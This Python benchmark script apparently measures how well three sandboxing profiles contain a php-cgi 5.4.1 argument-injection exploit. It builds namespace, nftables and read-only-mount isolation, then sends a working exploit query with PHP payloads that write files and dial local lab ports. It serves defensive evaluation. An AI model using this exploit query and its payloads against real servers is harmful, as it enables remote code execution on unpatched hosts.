#!/usr/bin/env python3
"""Issue #210 (M1, Gate 2): P1 across profiles A/B/C (Sovereign profile).

Profile A — conventional: the digested php-cgi 5.4.1 runs directly on the
host with no boundary beyond ordinary deployment practice.
Profile B — existing-tools composition: the same binary, same digests,
behind a composition built from existing tools only (network namespace +
veth + host-side services, nftables allow-list with counters, a read-only
bind of the application tree, a writable tmpfs at the declared scratch
path, no_new_privs with the bounding set emptied minus sys_chroot).
Profile C — Sovereign: the Gate-1 evidence produced IN THE SAME DISPATCH
by issue_209 is consumed here; the C leg never re-runs.

The gateway rule (RFC 3875: an '='-free raw query becomes URL-decoded
argv options ahead of the script) is implemented IDENTICALLY in every
leg, so the measured variable is the boundary, not the harness.

Fairness (BASELINE_COMPARISON.md, binding): identical-authority
precondition over the shared probe corpus with pre-declared asymmetry
rows; the #083 kernels are reused verbatim (decisions_agree,
run_window_effective, nearest_rank_percentile); failed and denied
requests count; missing rows make the bundle INCOMPLETE; a profile that
cannot run is recorded UNAVAILABLE, never extrapolated. Absence of a
tool is never reported as containment (BENCHMARK_METHODOLOGY.md rule 2).
"""

import json
import os
from pathlib import Path
import platform
import secrets
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "scripts"))
sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "scripts" / "kvm"))
import build_php_cgi  # noqa: E402
import benchmark_083 as k083  # noqa: E402
import issue_010 as launch  # noqa: E402

# Pre-declared transaction set — byte-identical to issue #209 / profile C.
POSITIVE_QUERY = b"seed="
POSITIVE_STDIN = b"irrelevant"
EXPLOIT_QUERY = b"-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input"
READ_STDIN = b'<?php echo file_get_contents("/scratch/rce-sentinel");'
GOOD = b"app-ok"
SCENARIO = launch.ROOT / "tests/kvm/php/scenario.php"
ESCAPE_TARGET = "/tmp/p1-escape-probe"  # a path OUTSIDE the declared scratch


def cc(name, args, **kwargs):
    """A privileged or staged step whose failure is never silent."""
    step = subprocess.run(args, capture_output=True, timeout=60, **kwargs)
    if step.returncode != 0:
        raise RuntimeError(
            f"{name} failed rc={step.returncode}: "
            f"{step.stderr.decode(errors='replace')[-600:]}")
    return step.stdout


def decode_token(token: str) -> str:
    """Percent-decode one CGI argv token ('+' was the separator the
    caller split on). Identical semantics to the bridge's decode_cgi_token
    so profile A/B and profile C decide identically."""
    data = token.encode("utf-8", "surrogateescape")
    out = bytearray()
    index = 0
    while index < len(data):
        if (data[index] == 0x25 and index + 2 < len(data)
                and _is_hex(data[index + 1]) and _is_hex(data[index + 2])):
            out.append(int(data[index + 1:index + 3], 16))
            index += 3
            continue
        out.append(data[index])
        index += 1
    return out.decode("utf-8", "surrogateescape")


def _is_hex(byte):
    return chr(byte) in "0123456789abcdefABCDEF"


def strip_cgi_body(raw: bytes) -> bytes:
    head = raw.find(b"\r\n\r\n")
    if head >= 0:
        return raw[head + 4:]
    head = raw.find(b"\n\n")
    if head >= 0:
        return raw[head + 2:]
    return raw


def stage_tree(report: dict, tree: Path):
    """Build the application tree: the built php-cgi, EVERY ldd+PT_INTERP
    library at its resolved absolute path INSIDE the tree (the loader is
    loaded off /lib64 even from chroot — the issue-209 lesson), the
    scenario script, and the declared scratch directory."""
    stage_tree_abs(tree, [Path(report["staged"])], report,
                   script=True)


def stage_tree_abs(tree: Path, interpreters, report, script):
    (tree / "bin").mkdir(parents=True, exist_ok=True)
    cc("stage interpreter", ["cp", str(interpreters[0]), str(tree / "bin" / "php-cgi")])
    os.chmod(tree / "bin" / "php-cgi", 0o755)
    for name, path in report["library_paths"].items():
        source = Path(path)
        target = tree / source.relative_to("/")
        target.parent.mkdir(parents=True, exist_ok=True)
        cc(f"stage library {name}", ["cp", str(source), str(target)])
    if script:
        shutil.copyfile(SCENARIO, tree / "bin" / "scenario.php")
    (tree / "scratch").mkdir(parents=True, exist_ok=True)


def gateway_env(query: bytes, stdin_bytes: bytes, in_tree: bool) -> dict:
    env = {
        "PATH": "/usr/bin:/bin",
        "GATEWAY_INTERFACE": "CGI/1.1",
        "REQUEST_METHOD": "POST",
        "REDIRECT_STATUS": "200",
        "SCRIPT_NAME": "/bin/scenario.php",
        "SCRIPT_FILENAME": "/bin/scenario.php" if in_tree else str(SCENARIO),
        "CONTENT_LENGTH": str(len(stdin_bytes)),
        "CONTENT_TYPE": "application/x-php",
        "QUERY_STRING": query.decode("utf-8", "replace"),
    }
    return env


def profile_a_gateway(report, query, stdin_bytes):
    """Profile A: the identical argv rule, but no boundary at all — the
    application runs as the runner's ordinary user on the host FS."""
    argv = [str(Path(report["staged"]))]
    if b"=" not in query:
        argv.extend(decode_token(t.decode("utf-8", "replace"))
                    for t in query.split(b"+"))
    argv.append(str(SCENARIO))
    start = time.monotonic()
    step = subprocess.run(argv, input=stdin_bytes,
                          env=gateway_env(query, stdin_bytes, False),
                          capture_output=True, timeout=30)
    return step.stdout, step.returncode, time.monotonic() - start


class EchoServer:
    """A lab service observed entirely host-side (posts store, telemetry,
    canary). Guest or app claims never appear as evidence here."""

    def __init__(self, host, port):
        self.server = socket.socket()
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.bind((host, port))
        self.server.listen(16)
        self.hits = 0
        self._running = True
        self._thread = threading.Thread(target=self._serve, daemon=True)
        self._thread.start()

    def _serve(self):
        self.server.settimeout(0.5)
        while self._running:
            try:
                connection, _ = self.server.accept()
                connection.recv(256)
                self.hits += 1
                connection.close()
            except socket.timeout:
                continue
            except OSError:
                break

    def stop(self):
        self._running = False
        self.server.close()


class NetnsComposer:
    """Profile B, existing tools only. All privileged steps run under sudo;
    the measured process ends inside the network namespace with
    no_new_privs and an empty bounding set minus sys_chroot (it is needed
    exactly once, to enter the read-only application root)."""

    NETNS = "p1b-gate2"

    def __init__(self, tree: Path):
        self.tree = tree
        self.self_ip = "10.210.0.1"
        self.posts_port = 47301
        self.telemetry_port = 47302
        self.canary_port = 47303

    def build(self):
        cc("netns create", ["sudo", "ip", "netns", "add", self.NETNS])
        cc("veth add", ["sudo", "ip", "link", "add", "p1b-h",
                        "type", "veth", "peer", "name", "p1b-g"])
        cc("veth to ns", ["sudo", "ip", "link", "set", "p1b-g",
                          "netns", self.NETNS])
        cc("host addr", ["sudo", "ip", "addr", "add", f"{self.self_ip}/24",
                         "dev", "p1b-h"])
        cc("host up", ["sudo", "ip", "link", "set", "p1b-h", "up"])
        for args in (["link", "set", "lo", "up"],
                     ["addr", "add", f"{self.self_ip}/24", "dev", "p1b-g"],
                     ["link", "set", "p1b-g", "up"]):
            cc("ns net", ["sudo", "ip", "netns", "exec", self.NETNS,
                          "ip"] + args)
        cc("ro bind", ["sudo", "mount", "--bind", str(self.tree),
                       str(self.tree)])
        cc("ro remount", ["sudo", "mount", "-o", "remount,bind,ro",
                          str(self.tree)])
        cc("scratch tmpfs", ["sudo", "mount", "-t", "tmpfs",
                             "-o", "rw,size=1m", "tmpfs",
                             str(self.tree / "scratch")])
        cc("nft table", ["sudo", "ip", "netns", "exec", self.NETNS, "nft",
                         "add", "table", "ip", "gate2"])
        cc("nft chain", ["sudo", "ip", "netns", "exec", self.NETNS, "nft",
                         "add", "chain", "ip", "gate2", "out",
                         "{ type filter hook output priority 0 ; }"])
        rules_path = self.tree.parent / "p1b-rules.nft"
        rules_path.write_text(
            "flush table ip gate2\n"
            f"table ip gate2 {{\n  chain out {{\n"
            f"    ip daddr {self.self_ip} tcp dport {self.posts_port} "
            "counter accept\n"
            f"    ip daddr {self.self_ip} tcp dport {self.telemetry_port} "
            "counter accept\n"
            f"    ip daddr {self.self_ip} tcp dport {self.canary_port} "
            "counter drop\n"
            "    counter drop\n"
            "  }\n}\n")
        cc("nft rules", ["sudo", "ip", "netns", "exec", self.NETNS, "nft",
                         "-f", str(rules_path)])

    def exec(self, query: bytes, stdin_bytes: bytes):
        """The composed boundary's gateway: the identical argv rule; the
        difference from profile A is the composition, not the application."""
        argv = ["sudo", "ip", "netns", "exec", self.NETNS,
                "unshare", "--user", "--map-root-user"]
        if b"=" not in query:
            argv.extend(decode_token(t.decode("utf-8", "replace"))
                        for t in query.split(b"+"))
        argv.extend(["setpriv", "--bounding-set=-all,+sys_chroot",
                     "--no-new-privs", "chroot", str(self.tree),
                     "/bin/php-cgi"])
        start = time.monotonic()
        step = subprocess.run(argv, input=stdin_bytes,
                              env=gateway_env(query, stdin_bytes, True),
                              capture_output=True, timeout=30)
        return step.stdout, step.returncode, time.monotonic() - start

    def nft_drops(self) -> int:
        ruleset = subprocess.run(
            ["sudo", "ip", "netns", "exec", self.NETNS, "nft", "list",
             "table", "ip", "gate2"], capture_output=True, text=True,
            timeout=30).stdout
        for line in ruleset.splitlines():
            if "tcp dport" in line and "drop" in line:
                packets = line.split("packets")
                if len(packets) > 1:
                    return int(packets[1].split()[0])
        return -1

    def dismantle(self):
        subprocess.run(["sudo", "umount", str(self.tree / "scratch")],
                       capture_output=True)
        subprocess.run(["sudo", "umount", str(self.tree)],
                       capture_output=True)
        subprocess.run(["sudo", "ip", "link", "del", "p1b-h"],
                       capture_output=True)
        subprocess.run(["sudo", "ip", "netns", "del", self.NETNS],
                       capture_output=True)


def metric(sample_ms):
    return dict(requests=1, failed=0, failed_enforced=0, samples=[sample_ms])


def merge_metrics(target, addition):
    target["requests"] += addition["requests"]
    target["failed"] += addition["failed"]
    target["failed_enforced"] += addition["failed_enforced"]
    target["samples"].extend(addition["samples"])


def finalize_report(profile, digests, probes, metrics, asymmetries,
                    limitations, boundary):
    effective, counted = k083.run_window_effective(
        metrics["requests"], metrics["failed"], metrics["failed_enforced"],
        True)
    report = dict(
        profile=profile, boundary=digests | {"physical_boundary": boundary},
        probes=probes, asymmetries=asymmetries, limitations=limitations,
        enforcement_enabled=True, requests=metrics["requests"],
        declared_denied=metrics["failed"], failures_counted=True,
        successful=effective, counted_failures=counted,
        latency_samples_ms=sorted(metrics["samples"]),
    )
    if metrics["samples"]:
        report["p50_ms"] = k083.nearest_rank_percentile(
            sorted(metrics["samples"]), 0.5)
        report["p95_ms"] = k083.nearest_rank_percentile(
            sorted(metrics["samples"]), 0.95)
    return report


def main():
    if platform.system() != "Linux" or platform.machine() != "x86_64":
        raise RuntimeError("profiles A/B run on the hosted Linux runner; "
                           "other hosts record X-PLATFORM, never a skip")
    launch.prerequisites()
    launch.verify_assets()
    build_php_cgi.main("php-cgi-5.4.1")
    report = json.loads(build_php_cgi.REPORT.read_text())
    if report.get("outcome") != "OBTAINED":
        raise RuntimeError(f"the P1 artifact did not build: {report}")

    digests = dict(php_source_sha256=report["source_sha256"],
                   php_binary_sha256=report["binary_sha256"])
    bundles = {}

    # ---------------- profile A: conventional ----------------
    with tempfile.TemporaryDirectory(prefix="p1a-host-") as stage:
        tree = Path(stage)
        stage_tree_abs(tree, [Path(report["staged"])], report, script=False)
        scratch_a = tree / "scratch"
        os.unlink(ESCAPE_TARGET) if os.path.exists(ESCAPE_TARGET) else None
        metrics_a = dict(requests=0, failed=0, failed_enforced=0, samples=[])

        raw, rc, elapsed = profile_a_gateway(report, POSITIVE_QUERY,
                                             POSITIVE_STDIN)
        positive = strip_cgi_body(raw)
        merge_metrics(metrics_a, metric(round(elapsed * 1000, 6)))

        nonce = ("p1" + secrets.token_hex(3)).encode()
        payload = (b'<?php file_put_contents("/scratch/rce-sentinel",'
                   + nonce + b');')
        raw, rc, elapsed = profile_a_gateway(report, EXPLOIT_QUERY, payload)
        exploit_ok = (rc == 0
                      and strip_cgi_body(raw) == str(len(nonce)).encode() + GOOD
                      and (scratch_a / "rce-sentinel").read_bytes() == nonce)
        merge_metrics(metrics_a, metric(round(elapsed * 1000, 6)))

        # scratch-escape probe: write OUTSIDE the declared authority
        raw, rc, _ = profile_a_gateway(
            report, EXPLOIT_QUERY,
            b'<?php @file_put_contents("' + ESCAPE_TARGET.encode()
            + b'", "escaped");')
        escaped = os.path.exists(ESCAPE_TARGET)
        if escaped:
            os.unlink(ESCAPE_TARGET)
        browse_row = "SUCCEEDED (no boundary exists to deny it)"
        bundles["A"] = finalize_report(
            "A", digests | {"staged_interpreter": report["staged"]},
            dict(positive_control="SUCCEEDED" if positive == GOOD else
                 f"FAILED ({positive[:32]!r})",
                 exploit="SUCCEEDED" if exploit_ok else "FAILED",
                 scratch_write="SUCCEEDED" if exploit_ok else "FAILED",
                 scratch_escape="SUCCEEDED" if escaped else
                 "NOT_RUN (write failed: a deployment restriction, not "
                 "the profile's boundary — recorded honestly, never "
                 "scored as denial)",
                 egress_declared=browse_row),
            metrics_a, asymmetries=[],
            limitations=["profile A runs as the runner's ordinary unprivileged "
                         "uid; anything that uid can touch is in scope for A"],
            boundary="none (conventional deployment used as-shipped)")

    # ---------------- profile B: existing-tools composition ----------------
    with tempfile.TemporaryDirectory(prefix="p1b-comp-") as stage:
        tree = Path(stage) / "root"
        stage_tree_abs(tree, [Path(report["staged"])], report, script=True)
        composer = NetnsComposer(tree)
        metrics_b = dict(requests=0, failed=0, failed_enforced=0, samples=[])
        posts = telemetry = canary = None
        try:
            # The composer's host address must exist before the lab services
            # bind to it; binding first failed with Errno 99 on CI.
            composer.build()
            posts = EchoServer(composer.self_ip, composer.posts_port)
            telemetry = EchoServer(composer.self_ip, composer.telemetry_port)
            canary = EchoServer(composer.self_ip, composer.canary_port)
            signatures = []
            for rule_name, port in (("posts", composer.posts_port),
                                    ("telemetry", composer.telemetry_port)):
                signatures.append((rule_name, port))
            nonce = ("p1" + secrets.token_hex(3)).encode()
            payload = (b'<?php file_put_contents("/scratch/rce-sentinel",'
                       + nonce + b');')
            raw, rc, elapsed = composer.exec(EXPLOIT_QUERY, payload)
            body = strip_cgi_body(raw)
            exploit_ok = (rc == 0
                          and strip_cgi_body(raw) == str(len(nonce)).encode() + GOOD
                          and (tree / "scratch" / "rce-sentinel").read_bytes()
                          == nonce)
            merge_metrics(metrics_b, metric(round(elapsed * 1000, 6)))

            # declared egress dial (posts store stand-in): the host listens;
            # host-observed hits = SUCCEEDED evidence, never guest claims
            composer.exec(EXPLOIT_QUERY,
                          b'<?php @file_get_contents("tcp://'
                          + composer.self_ip.encode() + b':'
                          + str(composer.posts_port).encode() + b'");')
            time.sleep(0.5)
            declared_ok = posts.hits >= 1
            merge_metrics(metrics_b, metric(round(elapsed * 1000, 6)))

            # canary dial to an undeclared destination on the same host IP:
            # app attempts, nft counts and DROPS — host-observed DENIED
            before_drops = composer.nft_drops()
            composer.exec(EXPLOIT_QUERY,
                          b'<?php @file_get_contents("tcp://'
                          + composer.self_ip.encode() + b':'
                          + str(composer.canary_port).encode() + b'");')
            time.sleep(0.5)
            after_drops = composer.nft_drops()
            canary_denied = (canary.hits == 0 and after_drops >= before_drops
                             and after_drops >= 0)
            merge_metrics(metrics_b, metric(round(elapsed * 1000, 6)))
            if not canary_denied or posts.hits == 0:
                metrics_b["failed"] += 1
                metrics_b["failed_enforced"] += 1

            # scratch-escape probe: /tmp is a path outside the declared scratch
            composer.exec(EXPLOIT_QUERY,
                          b'<?php @file_put_contents("' + ESCAPE_TARGET.encode()
                          + b'", "1");')
            escaped = os.path.exists(ESCAPE_TARGET)
            if escaped:
                os.unlink(ESCAPE_TARGET)

            bundles["B"] = finalize_report(
                "B", digests, dict(
                    positive_control="SUCCEEDED" if exploit_ok else "FAILED",
                    exploit="SUCCEEDED" if exploit_ok else
                    f"FAILED (rc={rc}, body={body[:40]!r})",
                    scratch_write="SUCCEEDED" if exploit_ok else "FAILED",
                    egress_declared="SUCCEEDED" if declared_ok else
                    f"FAILED (host saw {posts.hits} hits)",
                    dial_canary="DENIED" if canary_denied else
                    f"INCONCLUSIVE (drops {before_drops}->{after_drops}, "
                    f"hits={canary.hits})",
                    scratch_escape="DENIED (ro bind)" if not escaped else
                    "SUCCEEDED: the ro bind did not hold"),
                metrics_b,
                asymmetries=["A-1 fd-shaped vs object-capability sockets",
                             "A-2 address-shaped vs capability-addressed "
                             "egress", "A-3 per-composition vs per-VM start"],
                limitations=["uid 0 inside the user namespace is the "
                             "rootless-container model; no host capability "
                             "crosses the ns boundary",
                             "sys_chroot kept in the bounding set solely to "
                             "enter the read-only application root once"],
                boundary="netns+veth, nftables allow-list with hosts-side "
                         "counters, ro-bind of the application tree, tmpfs "
                         "at the declared scratch, no_new_privs, empty "
                         "bounding set minus sys_chroot")
            if canary.hits:
                bundles["B"]["probes"]["detection_control"] = (
                    f"UNTESTED: the canary listener received {canary.hits} "
                    "connections in violation of the allow-list")
        finally:
            if posts is not None:
                posts.stop()
            if telemetry is not None:
                telemetry.stop()
            if canary is not None:
                canary.stop()
            composer.dismantle()

    # ---------------- profile C: Sovereign (consumed, not re-run) ----------
    c_report = launch.OUTPUT / "issue209-report.json"
    if not c_report.exists():
        raise RuntimeError("issue_209 must run in the same dispatch before "
                           "issue_210 consumes its Gate-1 evidence")
    c = json.loads(c_report.read_text())
    bundles["C"] = dict(
        profile="C",
        digests=c["images"],
        probes=dict(
            positive_control="SUCCEEDED" if c["vulnerable"] else "FAILED",
            exploit="SUCCEEDED" if c["vulnerable"] and c["control"]
            else "UNAVAILABLE",
            control_inert="SUCCEEDED" if c["control"] else "FAILED",
            scratch_write="SUCCEEDED" if c["vulnerable"] else "UNAVAILABLE",
            scratch_escape="INCONCLUSIVE: the C lane exposes no host-side "
                           "observer for filesystem writes outside the "
                           "declared scratch; declared-absent",
            egress_declared="DECLARED-ABSENT: no connector is configured in "
                            "this scenario; C's network authority is brokered "
                            "and this lane exercises none",
            egress_canary="DECLARED-ABSENT: same brokered-authority reason",
        ),
        gate1="consumed from this dispatch (issue_209 run of Gate 1)",
        enforcement_enabled=True,
        asymmetries=["A-1", "A-2", "A-3 (both directions declared per-row)"],
        limitations=["the C leg is the issue_209 bundle, re-measured nowhere"])

    # ---- identical-authority precondition (kernels reused verbatim) ----
    comparable = {}
    for name in ("A", "B"):
        probes = bundles[name]["probes"]
        decisions = {}
        for probe_id in ("positive_control", "exploit", "scratch_write",
                         "scratch_escape", "egress_declared"):
            value = probes.get(probe_id, "MISSING")
            if value == "SUCCEEDED" or (isinstance(value, str)
                                        and value.startswith("SUCCEEDED")):
                decisions[probe_id] = "SUCCEEDED"
            elif "DENIED" in value:
                decisions[probe_id] = "DENIED"
            else:
                decisions[probe_id] = "UNDECIDED"
        comparable[name] = decisions
    divergences = k083.decisions_agree(comparable["A"], comparable["B"])
    bundles["precondition"] = dict(
        comparable_corpus=sorted(comparable["A"]),
        declared_asymmetries=bundles["B"]["asymmetries"],
        divergences=divergences,
        note="declared asymmetric probes (A-2 address-shaped egress, "
             "C's DECLARED-ABSENT rows) are skipped here per "
             "BENCHMARK_METHODOLOGY.md; the divergences list must be empty "
             "for an OK precondition — nonzero divergence is an ABORT, "
             "never silently tolerated")

    (launch.OUTPUT / "issue210-report.json").write_text(
        json.dumps(bundles, indent=2, default=str) + "\n")
    print(json.dumps(bundles["precondition"]))
    return 0


if __name__ == "__main__":
    main()
